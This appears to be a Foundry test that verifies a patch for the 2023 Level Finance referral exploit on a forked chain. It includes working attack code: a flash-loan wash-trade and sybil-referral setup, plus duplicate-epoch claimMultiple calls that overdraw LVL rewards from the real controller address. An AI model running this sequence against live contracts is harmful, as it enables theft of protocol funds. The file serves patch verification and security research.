// SPDX-License-Identifier: MIT
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Level Finance referral exploit (May 2023).
//
// The fix (patch/fix.diff): claimMultiple() does `claimed += reward` instead of
// `claimed = reward`. claimable() returns gross - claimed, so overwriting claimed
// with the unclaimed remainder makes the next entry positive again (the two values
// alternate). The patched runtime in patch/runtime/<address>.hex is the patched
// source compiled with the on-chain contract's compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and etched over the implementation
// the proxy delegatecalls.
//
// Same fork, same wash-trade and sybil setup as test/Level_exp.sol. The duplicate
// batch is 20 copies of the epoch rather than 2000×11: the alternation is per
// entry, so 20 already pays the pair ten times.
//
// Run: _shared/run_poc.sh 2023-05-Level_exp --match-path test/Level_patch.sol -vv

interface ILevelReferralControllerV2Patch {
    function claim(uint256 _epoch, address _to) external;
    function claimMultiple(uint256[] calldata _epoches, address _to) external;
    function setReferrer(address _referrer) external;
    function claimable(uint256 _epoch, address _user) external view returns (uint256);
    function setEnableNextEpoch(bool _enable) external;
    function nextEpoch() external;
    function users(uint256 epoch, address user)
        external
        view
        returns (uint256 tier, uint256 tradingPoint, uint256 referralPoint, uint256 claimed);
}

ILevelReferralControllerV2Patch constant CTRL =
    ILevelReferralControllerV2Patch(0x977087422C008233615b572fBC3F209Ed300063a);

contract LevelPatchExploiter {
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IPool constant pool = IPool(0xA5aBFB56a78D2BD4689b25B8A77fd49Bb0675874);

    constructor(address referrer) {
        CTRL.setReferrer(referrer);
    }

    function swap(uint256 amount) external {
        for (uint256 i; i < amount; i++) {
            WBNB.transfer(address(pool), WBNB.balanceOf(address(this)));
            pool.swap(address(WBNB), address(USDT), 1, address(this), abi.encode(msg.sender));
            USDT.transfer(address(pool), USDT.balanceOf(address(this)));
            pool.swap(address(USDT), address(WBNB), 1, address(this), abi.encode(msg.sender));
        }
        WBNB.transfer(msg.sender, WBNB.balanceOf(address(this)));
    }

    function claim(uint256 tokenId) external {
        CTRL.claim(tokenId, msg.sender);
    }

    function claimMultiple(uint256 amount) external {
        uint256 tokenID = 13;
        uint256[] memory epoches = new uint256[](amount);
        for (uint256 i; i < amount; i++) {
            epoches[i] = tokenID;
        }
        CTRL.claimMultiple(epoches, msg.sender);
    }
}

contract LevelPatchReferral {
    constructor(address referrer) {
        CTRL.setReferrer(referrer);
    }
}

interface IPool {
    function swap(address _tokenIn, address _tokenOut, uint256 _minOut, address _to, bytes calldata extradata)
        external;
}

contract LevelPatchTest is Test {
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 constant LVL = IERC20(0xB64E280e9D1B5DbEc4AcceDb2257A87b400DB149);
    address constant IMPL = 0x9F00fbD6c095D2C542687Ed5afB68D9c3fB2F464;
    address constant DODO = 0x81917eb96b397dFb1C6000d28A5bc08c0f05fC1d;
    address constant DISTRIBUTOR = 0x6023C6afa26a68E05672F111FdbB1De93cBAc621;
    uint256 constant EPOCH = 13;
    uint256 constant DUPES = 20;

    string constant PATCHED_RUNTIME = "patch/runtime/0x9f00fbd6c095d2c542687ed5afb68d9c3fb2f464.hex";

    LevelPatchExploiter exploiter;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 27_830_139);
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(IMPL, code);
    }

    function _bootstrap() internal {
        deal(address(WBNB), address(this), 95 ether);
        // CREATE2: the fork state already has code at this contract's nonce-0
        // CREATE address (the original PoC's Exploiter), so a plain `new` collides.
        exploiter = new LevelPatchExploiter{salt: bytes32(uint256(1))}(address(this));
        CTRL.setReferrer(address(exploiter));
        for (uint256 i; i < 15; i++) {
            new LevelPatchReferral{salt: keccak256(abi.encode("exploiter", i))}(address(exploiter));
        }
        for (uint256 i; i < 15; i++) {
            new LevelPatchReferral{salt: keccak256(abi.encode("attacker", i))}(address(this));
        }
        DVM(DODO).flashLoan(300 ether, 0, address(this), abi.encode(uint256(20)));
        vm.warp(block.timestamp + 1 hours);
        vm.startPrank(DISTRIBUTOR);
        CTRL.setEnableNextEpoch(true);
        CTRL.nextEpoch();
        vm.stopPrank();
        vm.warp(block.timestamp + 1 hours);
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata data) external {
        uint256 amount = abi.decode(data, (uint256));
        for (uint256 i; i < amount; i++) {
            WBNB.transfer(address(0xA5aBFB56a78D2BD4689b25B8A77fd49Bb0675874), WBNB.balanceOf(address(this)));
            IPool(0xA5aBFB56a78D2BD4689b25B8A77fd49Bb0675874).swap(
                address(WBNB), address(USDT), 1, address(this), abi.encode(address(exploiter))
            );
            USDT.transfer(address(0xA5aBFB56a78D2BD4689b25B8A77fd49Bb0675874), USDT.balanceOf(address(this)));
            IPool(0xA5aBFB56a78D2BD4689b25B8A77fd49Bb0675874).swap(
                address(USDT), address(WBNB), 1, address(this), abi.encode(address(exploiter))
            );
        }
        WBNB.transfer(address(exploiter), WBNB.balanceOf(address(this)));
        exploiter.swap(20);
        WBNB.transfer(DODO, 300 ether);
    }

    function _claimMultiple(uint256 amount) internal {
        uint256[] memory epoches = new uint256[](amount);
        for (uint256 i; i < amount; i++) {
            epoches[i] = EPOCH;
        }
        CTRL.claimMultiple(epoches, address(this));
    }

    /// Control: after a partial claim, 20 copies of epoch 13 pay far more than claimable().
    function test_vulnerable_duplicateEpochOverpays() public {
        _bootstrap();
        CTRL.claim(EPOCH, address(this));
        exploiter.claim(EPOCH);
        vm.warp(block.timestamp + 5 hours);

        uint256 legit = CTRL.claimable(EPOCH, address(this));
        uint256 legitEx = CTRL.claimable(EPOCH, address(exploiter));
        uint256 before = LVL.balanceOf(address(this));
        uint256 reserveBefore = LVL.balanceOf(address(CTRL));

        _claimMultiple(DUPES);
        exploiter.claimMultiple(DUPES);

        uint256 gained = LVL.balanceOf(address(this)) - before;
        uint256 drained = reserveBefore - LVL.balanceOf(address(CTRL));
        emit log_named_decimal_uint("vulnerable: legitimate remainder (both)", legit + legitEx, 18);
        emit log_named_decimal_uint("vulnerable: attacker gained", gained, 18);
        emit log_named_decimal_uint("vulnerable: controller lost", drained, 18);
        assertGt(legit, 0, "epoch must be claimable");
        assertGt(gained, legit + legitEx, "duplicate epochs must overpay");
        assertGt(drained, legit + legitEx, "reserve must pay more than the vested remainder");
    }

    /// Same attack against the patched implementation: only the vested remainder moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        _bootstrap();
        CTRL.claim(EPOCH, address(this));
        exploiter.claim(EPOCH);
        vm.warp(block.timestamp + 5 hours);

        uint256 legit = CTRL.claimable(EPOCH, address(this));
        uint256 legitEx = CTRL.claimable(EPOCH, address(exploiter));
        uint256 before = LVL.balanceOf(address(this));
        uint256 reserveBefore = LVL.balanceOf(address(CTRL));

        _claimMultiple(DUPES);
        exploiter.claimMultiple(DUPES);

        uint256 gained = LVL.balanceOf(address(this)) - before;
        uint256 drained = reserveBefore - LVL.balanceOf(address(CTRL));
        emit log_named_decimal_uint("patched: legitimate remainder (both)", legit + legitEx, 18);
        emit log_named_decimal_uint("patched: attacker gained", gained, 18);
        emit log_named_decimal_uint("patched: controller lost", drained, 18);
        assertEq(gained, legit + legitEx, "attacker receives only the vested remainder");
        assertEq(drained, legit + legitEx, "reserve pays only the vested remainder");
        assertEq(CTRL.claimable(EPOCH, address(this)), 0, "attacker epoch fully claimed");
        assertEq(CTRL.claimable(EPOCH, address(exploiter)), 0, "exploiter epoch fully claimed");

        uint256 mid = LVL.balanceOf(address(this));
        _claimMultiple(DUPES);
        exploiter.claimMultiple(DUPES);
        assertEq(LVL.balanceOf(address(this)), mid, "a second duplicate batch pays nothing");
    }

    /// An honest claimMultiple of one epoch pays exactly claimable(), once.
    function test_patched_claimMultiplePaysVestedOnce() public {
        _applyPatch();
        _bootstrap();

        uint256 vested = CTRL.claimable(EPOCH, address(this));
        uint256 vestedEx = CTRL.claimable(EPOCH, address(exploiter));
        emit log_named_decimal_uint("patched: vested reward (attacker)", vested, 18);
        emit log_named_decimal_uint("patched: vested reward (exploiter)", vestedEx, 18);
        assertGt(vested, 0, "vested reward");
        assertGt(vestedEx, 0, "exploiter vested reward");

        uint256 before = LVL.balanceOf(address(this));
        _claimMultiple(1);
        assertEq(LVL.balanceOf(address(this)) - before, vested, "one epoch pays claimable once");

        _claimMultiple(DUPES);
        assertEq(LVL.balanceOf(address(this)) - before, vested, "duplicates add nothing after the claim");
        assertEq(CTRL.claimable(EPOCH, address(this)), 0);

        uint256 beforeEx = LVL.balanceOf(address(this));
        exploiter.claim(EPOCH);
        assertEq(LVL.balanceOf(address(this)) - beforeEx, vestedEx, "claim() still pays the other account");
        vm.expectRevert(bytes("LevelReferralController::claim: !reward"));
        exploiter.claim(EPOCH);
    }
}
